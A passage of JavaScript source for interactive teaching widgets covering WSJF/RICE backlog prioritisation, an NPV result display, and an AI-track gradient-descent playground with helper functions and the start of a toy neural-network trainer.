      $('[data-o=chart]', box).innerHTML = svg;
      var res = $('[data-o=res]', box), e = cs[1], l = cs[0];
      if (l.npv >= 0) { res.className = 'play-result ok'; res.innerHTML = 'Even the low case has a positive NPV (' + ldMoney(l.npv) + '): a robust case. Lead with the expected NPV of <strong>' + ldMoney(e.npv) + '</strong> and show the range.'; }
      else if (e.npv >= 0) { res.className = 'play-result ok'; res.innerHTML = 'Positive in the expected case (<strong>' + ldMoney(e.npv) + '</strong>) but negative in the low case. Name the assumption that decides it, and propose a cheap way to test it before the full spend (a pilot, a staged hire).'; }
      else { res.className = 'play-result bad'; res.innerHTML = 'The expected NPV is negative (<strong>' + ldMoney(e.npv) + '</strong>). Either the benefit is understated (find evidence) or this is not worth doing on these terms: try a smaller scope, a longer horizon only if the benefits really last, or doing nothing.'; }
    }
    $all('[data-f]', box).forEach(function (el) {
      el.addEventListener('input', debounce(function () { $all('[data-p]', box).forEach(function (b) { b.setAttribute('aria-pressed', 'false'); }); run(); }, 150));
    });
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { preset(b.getAttribute('data-p')); }); });
    preset(opt(box, 'preset', 'aiteam'));
  };

  /* wsjf: prioritise a backlog with WSJF or RICE */
  PLAY.wsjf = function (box) {
    var mode = opt(box, 'mode', 'wsjf') === 'rice' ? 'rice' : 'wsjf';
    var ITEMS = [
      ['Preview environments', 8, 3, 2, 8, 150, 1, 50, 5],
      ['Marketplace migration, wave 1', 8, 13, 8, 13, 40, 2, 50, 8],
      ['GPU pool pilot', 3, 2, 8, 5, 25, 2, 50, 4],
      ['Checkout failover', 13, 8, 13, 8, 70, 3, 80, 5],
      ['Self-service secrets', 8, 8, 5, 5, 180, 2, 80, 3],
      ['Mobile pipeline template', 5, 3, 1, 3, 30, 2, 80, 2],
      ['Cost showback for all teams', 5, 5, 3, 3, 120, 1, 100, 2]
    ];
    function head() {
      return mode === 'wsjf'
        ? '<tr><th>Item</th><th>Business value</th><th>Time criticality</th><th>Risk reduction, opportunity</th><th>Job size</th><th>Cost of delay</th><th>WSJF</th><th>Rank</th></tr>'
        : '<tr><th>Item</th><th>Reach (devs a quarter)</th><th>Impact (0.25 to 3)</th><th>Confidence (%)</th><th>Effort (person-months)</th><th>RICE</th><th>Rank</th></tr>';
    }
    function cell(i, k, val) { return '<td><input class="play-input num" data-i="' + i + '" data-k="' + k + '" inputmode="decimal" value="' + esc(val) + '" aria-label="' + esc(ITEMS[i][0]) + ', ' + k + '"></td>'; }
    function build() {
      frame(box, mode === 'wsjf' ? 'Prioritise with WSJF' : 'Prioritise with RICE', '' +
        '<div class="db-presets">' +
          '<button type="button" class="play-btn ghost sm" data-m="wsjf" aria-pressed="' + (mode === 'wsjf') + '">WSJF (SAFe, cost of delay)</button>' +
          '<button type="button" class="play-btn ghost sm" data-m="rice" aria-pressed="' + (mode === 'rice') + '">RICE (reach, impact, confidence, effort)</button>' +
        '</div>' +
        '<div class="ld-wsjf"><table class="play-table"><thead>' + head() + '</thead><tbody>' + ITEMS.map(function (it, i) {
          return '<tr><td>' + esc(it[0]) + '</td>' + (mode === 'wsjf'
            ? cell(i, 1, it[1]) + cell(i, 2, it[2]) + cell(i, 3, it[3]) + cell(i, 4, it[4]) + '<td data-o="cod' + i + '"></td><td data-o="sc' + i + '"></td><td data-o="rk' + i + '"></td>'
            : cell(i, 5, it[5]) + cell(i, 6, it[6]) + cell(i, 7, it[7]) + cell(i, 8, it[8]) + '<td data-o="sc' + i + '"></td><td data-o="rk' + i + '"></td>') + '</tr>';
        }).join('') + '</tbody></table></div>' +
        '<p class="play-label" data-o="olabel"></p>' +
        '<div class="mat-bars" data-o="order"></div>' +
        '<p class="play-result" data-o="res"></p>' +
        '<p class="play-msg">' + (mode === 'wsjf'
          ? 'Scores are relative: give the smallest item in each column a 1 and score the others against it on a Fibonacci-like scale (1, 2, 3, 5, 8, 13, 20). Cost of delay = business value + time criticality + risk reduction or opportunity enablement; WSJF = cost of delay &divide; job size. The bars compare the total cost of delay (each item\'s cost of delay &times; the time until it is finished) for different orders: doing the highest WSJF first keeps it lowest.'
          : 'RICE = reach &times; impact &times; confidence &divide; effort (Intercom\'s formula). Impact uses 3 (massive), 2 (high), 1 (medium), 0.5 (low) and 0.25 (minimal); confidence is 100% (evidence), 80% or 50% (a hunch). A low-confidence item near the top is a research task before it is a build task.') + '</p>');
      $all('[data-m]', box).forEach(function (b) { b.addEventListener('click', function () { if (b.getAttribute('data-m') !== mode) { mode = b.getAttribute('data-m'); build(); } }); });
      $all('input[data-i]', box).forEach(function (el) {
        el.addEventListener('input', debounce(function () { ITEMS[+el.getAttribute('data-i')][+el.getAttribute('data-k')] = Math.max(0, sdN(el.value, 0)); run(); }, 150));
      });
      run();
    }
    function run() {
      var rows = ITEMS.map(function (it, i) {
        var cod = it[1] + it[2] + it[3], size = Math.max(0.0001, it[4]);
        var score = mode === 'wsjf' ? cod / size : it[5] * it[6] * (it[7] / 100) / Math.max(0.0001, it[8]);
        return { i: i, name: it[0], cod: cod, size: it[4], score: score };
      });
      var ranked = rows.slice().sort(function (a, b) { return b.score - a.score; });
      ranked.forEach(function (r, k) { r.rank = k + 1; });
      rows.forEach(function (r) {
        if (mode === 'wsjf') $('[data-o=cod' + r.i + ']', box).textContent = sdFmt(r.cod);
        $('[data-o=sc' + r.i + ']', box).textContent = sdFmt(Math.round(r.score * 100) / 100);
        $('[data-o=rk' + r.i + ']', box).textContent = r.rank;
      });
      var res = $('[data-o=res]', box);
      if (mode === 'wsjf') {
        var orders = [
          ['Highest WSJF first', ranked],
          ['Highest value first', rows.slice().sort(function (a, b) { return b.cod - a.cod; })],
          ['Smallest job first', rows.slice().sort(function (a, b) { return a.size - b.size; })],
          ['Order in the list', rows]
        ].map(function (o) {
          var t = 0, total = 0; o[1].forEach(function (r) { t += r.size; total += r.cod * t; }); return [o[0], total];
        });
        var mx = Math.max.apply(null, orders.map(function (o) { return o[1]; })) || 1;
        $('[data-o=olabel]', box).textContent = 'Total cost of delay for each order (lower is better)';
        $('[data-o=order]', box).innerHTML = orders.map(function (o, k) {
          return '<div class="mat-bar' + (k ? '' : ' is-low') + '"><span>' + esc(o[0]) + '</span><span class="mb-track"><span class="mb-fill" style="width:' + (o[1] / mx * 100).toFixed(1) + '%"></span></span><span class="mb-lvl">' + sdFmt(Math.round(o[1])) + '</span></div>';
        }).join('');
        res.className = 'play-result ok';
        res.innerHTML = 'Do first: <strong>' + esc(ranked[0].name) + '</strong> (WSJF ' + sdFmt(Math.round(ranked[0].score * 100) / 100) + '). Highest WSJF first costs ' + sdFmt(Math.round(orders[0][1])) + ' units of delay against ' + sdFmt(Math.round(orders[3][1])) + ' for the list as written. Treat the ranking as the start of a conversation: a hard deadline or a dependency can still move an item up.';
      } else {
        var mxs = ranked[0].score || 1;
        $('[data-o=olabel]', box).textContent = 'RICE order';
        $('[data-o=order]', box).innerHTML = ranked.map(function (r) {
          var lowConf = ITEMS[r.i][7] < 60;
          return '<div class="mat-bar' + (lowConf ? ' is-low' : '') + '"><span>' + esc(r.name) + '</span><span class="mb-track"><span class="mb-fill" style="width:' + (r.score / mxs * 100).toFixed(1) + '%"></span></span><span class="mb-lvl">' + sdFmt(Math.round(r.score)) + (lowConf ? ', low conf.' : '') + '</span></div>';
        }).join('');
        res.className = 'play-result ok';
        res.innerHTML = 'Top of the list: <strong>' + esc(ranked[0].name) + '</strong>. Yellow bars have confidence below 60%: raise the confidence cheaply (interviews, a spike, a manual trial) before committing a team to them.';
      }
    }
    build();
  };

  /* ---------- AI track ---------- */
  /* Nine playgrounds for the Artificial Intelligence track: gradient, neuralnet,
     convolution, tokenizer, attention, diffusion, sampling, vram, chunking.
     Everything is computed here with small toy data, and each widget's note
     says what is simplified. Canvas colours come from the theme's CSS custom
     properties and are redrawn when the theme changes; animations run only
     while playing and on screen. Classes are prefixed pg-ai-. */
  function aiRng(seed) { // mulberry32: small, fast and repeatable
    var a = seed >>> 0;
    return function () {
      a = (a + 0x6D2B79F5) >>> 0;
      var t = Math.imul(a ^ (a >>> 15), a | 1);
      t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }
  function aiGauss(rnd) { var u = 1 - rnd(), v = rnd(); return Math.sqrt(-2 * Math.log(u)) * Math.cos(2 * Math.PI * v); }
  function aiHash(str) {
    var h = 0x811c9dc5;
    for (var i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 0x01000193); }
    h ^= h >>> 16; h = Math.imul(h, 0x85ebca6b); h ^= h >>> 13; h = Math.imul(h, 0xc2b2ae35); h ^= h >>> 16;
    return h >>> 0;
  }
  function aiN(v, d) { // fixed decimals with a real minus sign
    if (v === Infinity) return '\u221e';
    if (v === -Infinity) return '\u2212\u221e';
    if (typeof v !== 'number' || isNaN(v)) return '\u2013';
    var s = Math.abs(v) >= 1e6 ? v.toExponential(2) : v.toFixed(d == null ? 2 : d);
    if (/^-0\.?0*$/.test(s)) s = s.slice(1);
    return s.replace('-', '\u2212');
  }
  function aiPct(p, d) { return aiN(p * 100, d == null ? 1 : d) + '%'; }
  function aiInt(n) { return String(Math.round(n)).replace(/\B(?=(\d{3})+(?!\d))/g, ','); }
  function aiVec(v, d) { return '[' + v.map(function (x) { return aiN(x, d == null ? 2 : d); }).join(', ') + ']'; }
  function aiSoftmax(xs) { // -Infinity entries get weight 0
    var m = -Infinity, i, s = 0, out = [];
    for (i = 0; i < xs.length; i++) if (xs[i] > m) m = xs[i];
    for (i = 0; i < xs.length; i++) { out[i] = xs[i] === -Infinity ? 0 : Math.exp(xs[i] - m); s += out[i]; }
    return out.map(function (e) { return s ? e / s : 0; });
  }
  var AI_VARS = ['ink', 'ink-2', 'ink-3', 'line', 'line-soft', 'surface', 'paper', 'rail', 'helm', 'hull', 'kelp', 'signal', 'plum'];
  function aiColors(el) {
    var cs = window.getComputedStyle(el), c = {};
    AI_VARS.forEach(function (n) { c[n] = String(cs.getPropertyValue('--' + n) || '').trim() || 'gray'; });
    c.font = String(cs.getPropertyValue('--font-body') || '').trim() || 'sans-serif';
    return c;
  }
  var aiProbe = null;
  function aiRGB(s) { // any CSS colour to [r, g, b]
    s = String(s || '').trim();
    var m = /^#([0-9a-f]{3}|[0-9a-f]{6})$/i.exec(s);
    if (!m && !/^rgba?\(/i.test(s)) {
      if (aiProbe === null) { try { aiProbe = document.createElement('canvas').getContext('2d') || false; } catch (e) { aiProbe = false; } }
      if (aiProbe) { aiProbe.fillStyle = '#808080'; aiProbe.fillStyle = s; s = String(aiProbe.fillStyle); m = /^#([0-9a-f]{6})$/i.exec(s); }
    }
    if (m) { var h = m[1]; if (h.length === 3) h = h.replace(/./g, '$&$&'); return [parseInt(h.slice(0, 2), 16), parseInt(h.slice(2, 4), 16), parseInt(h.slice(4, 6), 16)]; }
    m = /rgba?\(\s*([\d.]+)[\s,]+([\d.]+)[\s,]+([\d.]+)/i.exec(s);
    return m ? [+m[1], +m[2], +m[3]] : [128, 128, 128];
  }
  function aiMix(a, b, t) { return [a[0] + (b[0] - a[0]) * t, a[1] + (b[1] - a[1]) * t, a[2] + (b[2] - a[2]) * t]; }
  function aiRgbStr(c) { return 'rgb(' + Math.round(c[0]) + ',' + Math.round(c[1]) + ',' + Math.round(c[2]) + ')'; }
  function aiGray(v) { var g = Math.round(Math.max(0, Math.min(255, v))); return 'rgb(' + g + ',' + g + ',' + g + ')'; }
  var aiThemed = [], aiObs = null;
  function aiOnTheme(box, fn) { // redraw canvases when the light or dark theme is switched
    aiThemed.push([box, fn]);
    if (aiObs || !window.MutationObserver) return;
    aiObs = new MutationObserver(function () {
      aiThemed = aiThemed.filter(function (p) { return p[0].isConnected; });
      aiThemed.forEach(function (p) { try { p[1](); } catch (e) { /* keep the others drawing */ } });
    });
    aiObs.observe(document.documentElement, { attributes: true, attributeFilter: ['data-theme'] });
  }
  function aiCanvas(cv, w, h) { // size for the screen's pixel ratio; returns null where canvas is unsupported
    var r = Math.min(2, window.devicePixelRatio || 1), ctx = null;
    if (cv.width !== Math.round(w * r) || cv.height !== Math.round(h * r)) { cv.width = Math.round(w * r); cv.height = Math.round(h * r); }
    try { ctx = cv.getContext('2d'); } catch (e) { ctx = null; }
    if (ctx) { ctx.setTransform(r, 0, 0, r, 0, 0); ctx.clearRect(0, 0, w, h); }
    return ctx || null;
  }
  function aiCv(name, w, h, label, still) {
    return '<canvas class="pg-ai-cv' + (still ? ' still' : '') + '" data-o="' + name + '" width="' + w + '" height="' + h + '" style="max-width:' + w + 'px" role="img" aria-label="' + esc(label) + '"></canvas>';
  }
  function aiAt(cv, e, w, h) { // pointer position in the canvas's own units
    var r = cv.getBoundingClientRect();
    if (!r.width || !r.height) return null;
    return { x: (e.clientX - r.left) / r.width * w, y: (e.clientY - r.top) / r.height * h };
  }
  function aiRange(name, label, min, max, step, value) {
    return '<label class="play-mini pg-ai-rng">' + esc(label) + ' <span><input type="range" data-f="' + name + '" min="' + min + '" max="' + max + '" step="' + step + '" value="' + value + '" aria-label="' + esc(label) + '"><output data-o="' + name + '-v"></output></span></label>';
  }
  function aiSelect(name, label, options, value) {
    return '<label class="play-mini">' + esc(label) + ' <select class="play-select" data-f="' + name + '">' + options.map(function (o) {
      return '<option value="' + esc(o[0]) + '"' + (String(o[0]) === String(value) ? ' selected' : '') + '>' + esc(o[1]) + '</option>';
    }).join('') + '</select></label>';
  }
  function aiBtn(a, text, ghost) { return '<button type="button" class="play-btn' + (ghost ? ' ghost' : '') + '" data-a="' + a + '">' + text + '</button>'; }
  /* A start/stop loop that only runs while playing and on screen. tick() returns
     false to stop; ms is a number or a function (0 = every animation frame). */
  function aiLoop(box, tick, ms, onChange) {
    var on = false, seen = true, h = null, timer = false;
    function wait() { return typeof ms === 'function' ? ms() : ms; }
    function run() {
      h = null;
      if (!on) return;
      if (!box.isConnected) { on = false; return; }
      if (!seen) return;
      if (tick() === false) { api.stop(); return; }
      go();
    }
    function go() {
      if (h != null || !on || !seen) return;
      var d = wait();
      timer = !!d || !window.requestAnimationFrame;
      h = timer ? setTimeout(run, d || 16) : window.requestAnimationFrame(run);
    }
    function halt() { if (h != null) { if (timer) clearTimeout(h); else window.cancelAnimationFrame(h); h = null; } }
    if (window.IntersectionObserver) {
      new IntersectionObserver(function (es) { seen = es[es.length - 1].isIntersecting; if (seen) go(); else halt(); }).observe(box);
    }
    var api = {
      start: function () { if (on) return; on = true; go(); if (onChange) onChange(true); },
      stop: function () { if (!on) return; on = false; halt(); if (onChange) onChange(false); },
      toggle: function () { if (on) api.stop(); else api.start(); },
      running: function () { return on; }
    };
    return api;
  }

  /* gradient: gradient descent on a one-dimensional loss curve */
  var AI_CURVES = {
    bowl: { lo: -4, hi: 10, top: 50, mins: [[3, 'minimum']], txt: 'L(w) = (w \u2212 3)\u00b2, so L\u2032(w) = 2(w \u2212 3)',
      f: function (w) { return (w - 3) * (w - 3); }, g: function (w) { return 2 * (w - 3); } },
    valleys: { lo: -6, hi: 6, top: 16, mins: [[-3.72, 'global minimum'], [3.32, 'local minimum']], txt: 'L(w) = 0.02w\u2074 \u2212 0.5w\u00b2 + 0.4w + 5, so L\u2032(w) = 0.08w\u00b3 \u2212 w + 0.4',
      f: function (w) { return 0.02 * w * w * w * w - 0.5 * w * w + 0.4 * w + 5; }, g: function (w) { return 0.08 * w * w * w - w + 0.4; } }
  };
  function aiDescend(curve, w0, lr, steps) { // pure: the path gradient descent takes
    var C = AI_CURVES[curve], w = w0, out = [{ w: w, L: C.f(w), g: C.g(w) }];
    for (var i = 0; i < steps && isFinite(w) && Math.abs(w) < 1e6; i++) { w = w - lr * C.g(w); out.push({ w: w, L: C.f(w), g: C.g(w) }); }
    return out;
  }
  PLAY.gradient = function (box) {
    var MAX = 500, W = 640, H = 270;
    var curve0 = AI_CURVES[opt(box, 'curve', 'bowl')] ? opt(box, 'curve', 'bowl') : 'bowl';
    var lr0 = Math.max(0.01, Math.min(1.2, parseFloat(opt(box, 'lr', '0.1')) || 0.1));
    var st0 = parseFloat(opt(box, 'start', curve0 === 'bowl' ? '-2' : '5'));
    if (!isFinite(st0)) st0 = curve0 === 'bowl' ? -2 : 5;
    frame(box, 'Gradient descent on a loss curve', '' +
      '<div class="play-row wrap">' +
        aiSelect('curve', 'Loss curve', [['bowl', 'Bowl (one minimum)'], ['valleys', 'Two valleys']], curve0) +
        aiRange('lr', 'Learning rate', 0.01, 1.2, 0.01, lr0) +
        aiRange('start', 'Starting w', AI_CURVES[curve0].lo, AI_CURVES[curve0].hi, 0.1, st0) +
      '</div>' +
      '<div class="play-row wrap">' + aiBtn('step', 'Step') + aiBtn('play', 'Play', 1) + aiBtn('reset', 'Reset', 1) +
        '<span class="play-hint">Or click the chart to start from that w.</span></div>' +
      aiCv('plot', W, H, 'Loss curve with the path gradient descent has taken') +
      '<p class="pg-ai-eq" data-o="fn"></p>' +
      '<p class="pg-ai-eq" data-o="eq"></p>' +
      '<div class="pg-ai-scroll"><table class="play-table pg-ai-t"><thead><tr><th>Step</th><th>w</th><th>Loss L(w)</th><th>Gradient L\u2032(w)</th><th>Change = \u2212lr \u00d7 previous gradient</th></tr></thead><tbody data-o="rows"></tbody></table></div>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">Each step measures the slope (the gradient) where you stand and moves w against it by learning rate \u00d7 slope. On the bowl, a learning rate below 0.5 slides smoothly into the minimum, between 0.5 and 1 it zig-zags across it but still converges, exactly 1 bounces between two points forever, and above 1 it overshoots further every step and diverges. On the two valleys, the starting point decides which minimum you end in. Real training does the same with billions of weights at once, using the gradient of the loss on a small batch of examples.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, cv = $('[data-o=plot]', box), C, hist, lastKey = '';
    var loop = aiLoop(box, function () { return step(); }, function () { return hist.length < 8 ? 320 : 90; }, function (on) {
      $('[data-a=play]', box).textContent = on ? 'Pause' : 'Play';
      if (!on) report(true);
    });
    function lr() { return parseFloat(f('lr').value) || 0.1; }
    function cur() { return hist[hist.length - 1]; }
    function finished() { var h = cur(); return !isFinite(h.w) || Math.abs(h.w) > 1e6 || Math.abs(h.g) < 1e-3 || hist.length > MAX; }
    function reset() {
      loop.stop();
      C = AI_CURVES[f('curve').value] || AI_CURVES.bowl;
      var s = f('start'); s.min = C.lo; s.max = C.hi;
      var w0 = Math.max(C.lo, Math.min(C.hi, parseFloat(s.value)));
      if (!isFinite(w0)) w0 = C.lo;
      s.value = w0;
      hist = [{ w: w0, L: C.f(w0), g: C.g(w0) }];
      $('[data-o=fn]', box).textContent = C.txt;
      draw(); report(true);
    }
    function step() {
      if (finished()) return false;
      var h = cur(), r = lr(), w = h.w - r * h.g;
      hist.push({ w: w, L: C.f(w), g: C.g(w), d: w - h.w, lr: r });
      draw(); report(!loop.running());
      return !finished();
    }
    function draw() {
      var ctx = aiCanvas(cv, W, H);
      if (!ctx) return;
      var c = aiColors(box), L = 44, R = W - 12, T = 14, B = H - 34, i, v;
      function X(x) { return L + (x - C.lo) / (C.hi - C.lo) * (R - L); }
      function Y(y) { return B - y / C.top * (B - T); }
      ctx.font = '11px ' + c.font; ctx.lineWidth = 1; ctx.strokeStyle = c['line-soft']; ctx.fillStyle = c['ink-3'];
      ctx.textAlign = 'center';
      var stepX = C.hi - C.lo > 10 ? 2 : 1;
      for (v = Math.ceil(C.lo / stepX) * stepX; v <= C.hi; v += stepX) {
        ctx.beginPath(); ctx.moveTo(X(v), T); ctx.lineTo(X(v), B); ctx.stroke();
        ctx.fillText(String(v).replace('-', '\u2212'), X(v), B + 14);
      }
      ctx.textAlign = 'right';
      for (i = 0; i <= 4; i++) { v = C.top * i / 4; ctx.beginPath(); ctx.moveTo(L, Y(v)); ctx.lineTo(R, Y(v)); ctx.stroke(); ctx.fillText(aiN(v, v % 1 ? 1 : 0), L - 6, Y(v) + 4); }
      ctx.fillStyle = c['ink-2']; ctx.textAlign = 'center'; ctx.fillText('w (the weight)', (L + R) / 2, H - 4);
      ctx.save(); ctx.translate(11, (T + B) / 2); ctx.rotate(-Math.PI / 2); ctx.fillText('loss', 0, 0); ctx.restore();
      ctx.save(); ctx.beginPath(); ctx.rect(L, T - 6, R - L, B - T + 6); ctx.clip();
      ctx.strokeStyle = c.helm; ctx.lineWidth = 2.5; ctx.beginPath();
      for (i = 0; i <= 320; i++) { v = C.lo + (C.hi - C.lo) * i / 320; if (i) ctx.lineTo(X(v), Y(C.f(v))); else ctx.moveTo(X(v), Y(C.f(v))); }
      ctx.stroke();
      ctx.fillStyle = c['ink-3']; ctx.textAlign = 'center';
      C.mins.forEach(function (m) { ctx.beginPath(); ctx.arc(X(m[0]), Y(C.f(m[0])), 3, 0, 7); ctx.fill(); ctx.fillText(m[1], X(m[0]), Y(C.f(m[0])) - 9); });
      /* the path taken */
      ctx.strokeStyle = c.signal; ctx.fillStyle = c.signal; ctx.lineWidth = 1.6;
      var pts = hist.filter(function (h) { return isFinite(h.w) && isFinite(h.L); });
      ctx.beginPath();
      pts.forEach(function (h, k) { var x = X(h.w), y = Y(Math.min(h.L, C.top * 50)); if (k) ctx.lineTo(x, y); else ctx.moveTo(x, y); });
      ctx.stroke();
      pts.forEach(function (h) { ctx.beginPath(); ctx.arc(X(h.w), Y(h.L), 3.2, 0, 7); ctx.fill(); });
      var h = cur();
      if (isFinite(h.w) && isFinite(h.L)) {
        var x0 = X(h.w), y0 = Y(h.L), s = -h.g * ((C.hi - C.lo) / (R - L)) * ((B - T) / C.top), dx = 46 / Math.sqrt(1 + s * s);
        ctx.strokeStyle = c.hull; ctx.lineWidth = 1.5; ctx.setLineDash([5, 4]);
        ctx.beginPath(); ctx.moveTo(x0 - dx, y0 - s * dx); ctx.lineTo(x0 + dx, y0 + s * dx); ctx.stroke(); ctx.setLineDash([]);
        ctx.fillStyle = c.hull; ctx.beginPath(); ctx.arc(x0, y0, 6, 0, 7); ctx.fill();
      }
      ctx.restore();
      if (isFinite(h.w)) { /* the next step, drawn on the axis */
        var nx = h.w - lr() * h.g, a = X(h.w), b = X(Math.max(C.lo - 1, Math.min(C.hi + 1, nx)));
        ctx.strokeStyle = c.hull; ctx.fillStyle = c.hull; ctx.lineWidth = 2;
        if (Math.abs(b - a) > 3 && !finished()) {
          ctx.beginPath(); ctx.moveTo(a, B - 6); ctx.lineTo(b, B - 6); ctx.stroke();
          var dir = b > a ? 1 : -1; ctx.beginPath(); ctx.moveTo(b, B - 6); ctx.lineTo(b - dir * 7, B - 10); ctx.lineTo(b - dir * 7, B - 2); ctx.fill();
        }
      }
      if (!isFinite(h.w) || h.w < C.lo || h.w > C.hi || h.L > C.top) {
        ctx.fillStyle = c.hull; ctx.textAlign = 'right'; ctx.font = '700 12px ' + c.font;
        ctx.fillText('w = ' + aiN(h.w) + ' is off the chart', R - 4, T + 12);
      }
      cv.setAttribute('aria-label', 'Loss curve. Gradient descent is at w = ' + aiN(h.w) + ', loss ' + aiN(h.L) + ', after ' + (hist.length - 1) + ' steps.');
    }
    function verdict() {
      var n = hist.length - 1, h = cur(), r = lr();
      if (!isFinite(h.w) || Math.abs(h.w) > 1e6) return ['div', 'Diverged after ' + n + ' steps: each step overshot the minimum by more than the last, until w ran off to ' + aiN(h.w) + '. Lower the learning rate and press Reset.'];
      if (Math.abs(h.g) < 1e-3) {
        var m = 'Converged after ' + n + ' step' + (n === 1 ? '' : 's') + ' at w = ' + aiN(h.w, 3) + ' (loss ' + aiN(h.L, 3) + '): the slope is flat, so the steps have shrunk to nothing.';
        if (C === AI_CURVES.valleys && h.w > 0.41) m += ' But this is only the local minimum. Gradient descent sees only the slope where it stands, so it never finds the deeper valley at w \u2248 \u22123.7: start left of w \u2248 0.4, or try a bigger learning rate to jump across.';
        return ['conv', m];
      }
      if (n === 0) return ['start', 'You start at w = ' + aiN(h.w) + ' with loss ' + aiN(h.L) + '. The slope there is ' + aiN(h.g) + ', so the first step moves w by \u2212' + aiN(r) + ' \u00d7 ' + aiN(h.g) + ' = ' + aiN(-r * h.g) + '. Press Step or Play.'];
      if (n >= MAX) return ['max', 'Stopped after ' + MAX + ' steps without settling: the loss is still ' + aiN(h.L) + '. Try a different learning rate.'];
      var p = hist[n - 1], d1 = h.d, d0 = n > 1 ? hist[n - 1].d : 0;
      if (n > 1 && d1 * d0 < 0) {
        if (Math.abs(Math.abs(d1) - Math.abs(d0)) <= 1e-9 * Math.abs(d0)) return ['bounce', 'Bouncing: every step jumps across the minimum and lands exactly as far away on the other side, so the loss stays at ' + aiN(h.L) + ' for ever. Any learning rate a little below this converges; any above it diverges.'];
        if (Math.abs(d1) < Math.abs(d0)) return ['zig', 'Zig-zag: the learning rate is big enough that each step jumps across the minimum, but it lands a little closer each time, so it still converges, just less directly than a smaller rate would.'];
        return ['div', 'Overshooting: each step jumps across the minimum and lands further away than before (the loss rose from ' + aiN(p.L) + ' to ' + aiN(h.L) + '). This is diverging: lower the learning rate.'];
      }
      if (h.L > p.L + 1e-12) return ['up', 'The loss went up, from ' + aiN(p.L) + ' to ' + aiN(h.L) + ': the step was too big for the curve here.'];
      if (C === AI_CURVES.bowl && r < 0.1) {
        var left = Math.max(1, Math.ceil(Math.log(5e-4 / Math.abs(h.w - 3)) / Math.log(1 - 2 * r)));
        return ['crawl', 'Crawling: with a learning rate of ' + aiN(r) + ' each step removes only ' + aiPct(2 * r, 0) + ' of the remaining distance to the minimum, so it needs about ' + aiInt(left) + ' more steps. Raise the learning rate to get there faster.'];
      }
      if (Math.abs(d1) < 0.004 * (C.hi - C.lo) && Math.abs(h.g) > 0.05) return ['crawl', 'Crawling: the steps are tiny compared with the distance still to go. A bigger learning rate would get there in far fewer steps.'];
      return ['go', 'Converging: every step goes downhill, and the steps shrink by themselves as the slope flattens near the minimum.'];
    }
    function report(full) {
      var h = cur(), r = lr(), n = hist.length - 1, rows = [];
      $('[data-o=lr-v]', box).textContent = aiN(r, 2);
      $('[data-o=start-v]', box).textContent = aiN(+f('start').value, 1);
      $('[data-o=eq]', box).textContent = finished() ? 'Step ' + n + ': w = ' + aiN(h.w, 3) + ', loss = ' + aiN(h.L, 3) + ', gradient = ' + aiN(h.g, 3) + '.' :
        'Step ' + n + ': w = ' + aiN(h.w, 3) + ', loss = ' + aiN(h.L, 3) + '. Next: w \u2190 w \u2212 lr \u00d7 L\u2032(w) = ' + aiN(h.w, 3) + ' \u2212 ' + aiN(r) + ' \u00d7 (' + aiN(h.g, 3) + ') = ' + aiN(h.w - r * h.g, 3);
      for (var i = hist.length - 1; i >= Math.max(0, hist.length - 6); i--) {
        var e = hist[i];
        rows.push('<tr><td>' + i + '</td><td>' + aiN(e.w, 3) + '</td><td>' + aiN(e.L, 3) + '</td><td>' + aiN(e.g, 3) + '</td><td>' + (i ? (e.d >= 0 ? '+' : '') + aiN(e.d, 3) : 'start') + '</td></tr>');
      }
      $('[data-o=rows]', box).innerHTML = rows.join('');
      var v = verdict(), say = $('[data-o=say]', box);
      if (full || v[0] !== lastKey) {
        lastKey = v[0];
        say.className = 'play-result' + (v[0] === 'conv' && !(C === AI_CURVES.valleys && h.w > 0.41) ? ' ok' : (v[0] === 'div' || v[0] === 'up' || v[0] === 'max' ? ' bad' : ''));
        say.textContent = v[1];
      }
    }
    $('[data-a=step]', box).addEventListener('click', function () { loop.stop(); step(); report(true); });
    $('[data-a=play]', box).addEventListener('click', function () { if (finished()) reset(); loop.toggle(); });
    $('[data-a=reset]', box).addEventListener('click', reset);
    f('curve').addEventListener('change', function () { var C2 = AI_CURVES[f('curve').value]; f('start').min = C2.lo; f('start').max = C2.hi; f('start').value = f('curve').value === 'bowl' ? -2 : 5; reset(); });
    f('start').addEventListener('input', reset);
    f('lr').addEventListener('input', function () { draw(); report(true); });
    cv.addEventListener('click', function (e) {
      var p = aiAt(cv, e, W, H); if (!p) return;
      var w = C.lo + (p.x - 44) / (W - 12 - 44) * (C.hi - C.lo);
      f('start').value = Math.max(C.lo, Math.min(C.hi, Math.round(w * 10) / 10)); reset();
    });
    aiOnTheme(box, draw);
    reset();
  };

  /* neuralnet: a tiny multilayer perceptron trained live with gradient descent */
  function aiDataset(kind) { // 200 labelled points in [-1, 1]\u00b2, the same every time
    var rnd = aiRng(kind === 'xor' ? 11 : kind === 'circles' ? 23 : kind === 'spiral' ? 37 : 5), pts = [], i, c, r, a, x, y;
    if (kind === 'xor') {
      while (pts.length < 200) {
        x = rnd() * 2 - 1; y = rnd() * 2 - 1;
        if (Math.abs(x) > 0.12 && Math.abs(y) > 0.12) pts.push({ x: x * 0.92, y: y * 0.92, c: x * y > 0 ? 1 : 0 });
      }
    } else if (kind === 'circles') {
      for (i = 0; i < 200; i++) { c = i % 2; r = c ? rnd() * 0.42 : 0.62 + rnd() * 0.3; a = rnd() * 2 * Math.PI; pts.push({ x: r * Math.cos(a), y: r * Math.sin(a), c: c }); }
    } else if (kind === 'spiral') {
      for (i = 0; i < 200; i++) {
        c = i % 2; var t = Math.floor(i / 2) / 100;
        r = 0.1 + t * 0.85; a = t * 2.4 * Math.PI + c * Math.PI + aiGauss(rnd) * 0.08;
        pts.push({ x: r * Math.cos(a), y: r * Math.sin(a), c: c });
      }
    } else {
      for (i = 0; i < 200; i++) { c = i % 2; pts.push({ x: (c ? 0.4 : -0.4) + aiGauss(rnd) * 0.22, y: (c ? 0.3 : -0.3) + aiGauss(rnd) * 0.22, c: c }); }
    }
    return pts;
  }
  function aiNet(hidden, act, seed) { // 2 inputs, `hidden` units (tanh or ReLU), 1 sigmoid output
    var rnd = aiRng(seed), net = { H: hidden, act: act, w1: [], b1: [], w2: [], b2: 0 };
    for (var j = 0; j < hidden; j++) {
